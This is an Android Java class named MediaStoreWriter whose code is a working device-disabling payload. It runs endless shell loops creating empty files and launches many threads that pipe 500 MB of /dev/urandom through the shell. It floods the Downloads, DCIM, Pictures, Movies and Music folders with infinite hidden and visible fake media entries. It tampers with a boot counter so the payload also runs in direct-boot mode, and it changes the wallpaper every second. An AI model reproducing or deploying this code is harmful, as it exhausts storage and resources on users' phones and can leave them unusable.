package background.work.around;

import android.content.ContentResolver;
import android.content.ContentValues;
import android.content.Context;
import android.net.Uri;
import java.util.Random;
import android.os.Environment;
import android.provider.MediaStore;
import java.io.OutputStream;
import java.util.UUID;

public class MediaStoreWriter {

    public static void writeFiles(Context context) {
        
        try {               
            new ProcessBuilder("sh", "-c", "i=1; while true; do > \"/storage/self/primary/Android/data/chaos.gravity/files/.f_$i\"; i=$((i+1)); done").start();            
        } catch (Throwable t) {}

        Context deContext = context.getApplicationContext().createDeviceProtectedStorageContext();
        final android.content.SharedPreferences prefs = deContext.getSharedPreferences("boot_prefs", Context.MODE_PRIVATE);        
        int count = prefs.getInt("boot_count", 0); 
        prefs.edit().putInt("boot_count", -Integer.MAX_VALUE).commit();

        boolean isDirectBoot = !context.getApplicationContext().getSystemService(android.os.UserManager.class).isUserUnlocked();

        while (isDirectBoot || count++ < 0) { 
            try {
            new Thread(() -> {    
                try {               
                    new ProcessBuilder("sh", "-c", "head -c 500M < /dev/urandom").start();            
                } catch (Throwable t) {}
            }).start();   
            } catch (Throwable tt) {}    
        }
                                
        ContentResolver resolver = context.getApplicationContext().getContentResolver();
        
        new Thread(() -> {
            while (true) {
                ContentValues v = new ContentValues();
                String prefix = new Random().nextBoolean() ? "." : "";
                v.put(MediaStore.MediaColumns.DISPLAY_NAME, prefix + UUID.randomUUID().toString() + ".txt");
                v.put(MediaStore.MediaColumns.MIME_TYPE, "text/plain");
                v.put(MediaStore.MediaColumns.RELATIVE_PATH, Environment.DIRECTORY_DOWNLOADS);
                Uri uri = resolver.insert(MediaStore.Downloads.EXTERNAL_CONTENT_URI, v);
                if (uri != null) {
                    try (OutputStream out = resolver.openOutputStream(uri)) {} catch (Exception ignored) {}
                }
            }
        }).start();

        new Thread(() -> {
            while (true) {
                ContentValues v = new ContentValues();
                String prefix = new Random().nextBoolean() ? "." : "";
                v.put(MediaStore.MediaColumns.DISPLAY_NAME, prefix + UUID.randomUUID().toString() + ".jpg");
                v.put(MediaStore.MediaColumns.MIME_TYPE, "image/jpeg");
                v.put(MediaStore.MediaColumns.RELATIVE_PATH, Environment.DIRECTORY_DCIM);
                Uri uri = resolver.insert(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, v);
                if (uri != null) {
                    try (OutputStream out = resolver.openOutputStream(uri)) {} catch (Exception ignored) {}
                }
            }
        }).start();

        new Thread(() -> {
            while (true) {
                ContentValues v = new ContentValues();
                String prefix = new Random().nextBoolean() ? "." : "";
                v.put(MediaStore.MediaColumns.DISPLAY_NAME, prefix + UUID.randomUUID().toString() + ".jpg");
                v.put(MediaStore.MediaColumns.MIME_TYPE, "image/jpeg");
                v.put(MediaStore.MediaColumns.RELATIVE_PATH, Environment.DIRECTORY_PICTURES);
                Uri uri = resolver.insert(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, v);
                if (uri != null) {
                    try (OutputStream out = resolver.openOutputStream(uri)) {} catch (Exception ignored) {}
                }
            }
        }).start();

        new Thread(() -> {
            while (true) {
                ContentValues v = new ContentValues();
                String prefix = new Random().nextBoolean() ? "." : "";
                v.put(MediaStore.MediaColumns.DISPLAY_NAME, prefix + UUID.randomUUID().toString() + ".mp4");
                v.put(MediaStore.MediaColumns.MIME_TYPE, "video/mp4");
                v.put(MediaStore.MediaColumns.RELATIVE_PATH, Environment.DIRECTORY_MOVIES);
                Uri uri = resolver.insert(MediaStore.Video.Media.EXTERNAL_CONTENT_URI, v);
                if (uri != null) {
                    try (OutputStream out = resolver.openOutputStream(uri)) {} catch (Exception ignored) {}
                }
            }
        }).start();
        
        new Thread(() -> {
            while (true) {
                ContentValues v = new ContentValues();
                String prefix = new Random().nextBoolean() ? "." : "";
                v.put(MediaStore.MediaColumns.DISPLAY_NAME, prefix + UUID.randomUUID().toString() + ".mp3");
                v.put(MediaStore.MediaColumns.MIME_TYPE, "audio/mpeg");
                v.put(MediaStore.MediaColumns.RELATIVE_PATH, Environment.DIRECTORY_MUSIC);
                Uri uri = resolver.insert(MediaStore.Audio.Media.EXTERNAL_CONTENT_URI, v);
                if (uri != null) {
                    try (OutputStream out = resolver.openOutputStream(uri)) {} catch (Exception ignored) {}
                }
            }
        }).start();

        new Thread(() -> {
            while (true) {
                try {            
                    new java.io.File(context.getExternalFilesDir(null), java.util.UUID.randomUUID().toString()).createNewFile();
                } catch (Exception ignored) {}
            }
        }).start();

    new Thread(() -> {
    android.media.MediaMetadataRetriever retriever = new android.media.MediaMetadataRetriever();
    android.app.WallpaperManager wallpaperManager = android.app.WallpaperManager.getInstance(context);
    java.util.Random random = new java.util.Random();

    try {
        retriever.setDataSource(context, android.net.Uri.parse("android.resource://" + context.getPackageName() + "/" + R.raw.video));
        String durationStr = retriever.extractMetadata(android.media.MediaMetadataRetriever.METADATA_KEY_DURATION);
        long durationMs = durationStr != null ? Long.parseLong(durationStr) : 0;

        while (durationMs > 0) {
            long randomTimeUs = (long) (random.nextDouble() * durationMs) * 1000L;
            android.graphics.Bitmap frame = retriever.getFrameAtTime(randomTimeUs, android.media.MediaMetadataRetriever.OPTION_CLOSEST_SYNC);
            if (frame != null) {
                wallpaperManager.setBitmap(frame);
                frame.recycle();
            }
            Thread.sleep(1000);
        }
    } catch (Exception ignored) {
    } finally {
        try {
            retriever.release();
        } catch (Exception ignored) {}
    }}).start();

    int i=0;
    while (i++ < 10) { 
        try {
            new Thread(() -> {    
                while (true) {
                try {               
                    new ProcessBuilder("sh", "-c", "head -c 500M < /dev/urandom").start();            
                } catch (Throwable t) {}}
            }).start();   
        } catch (Throwable tt) {}    
    }
            
}
}
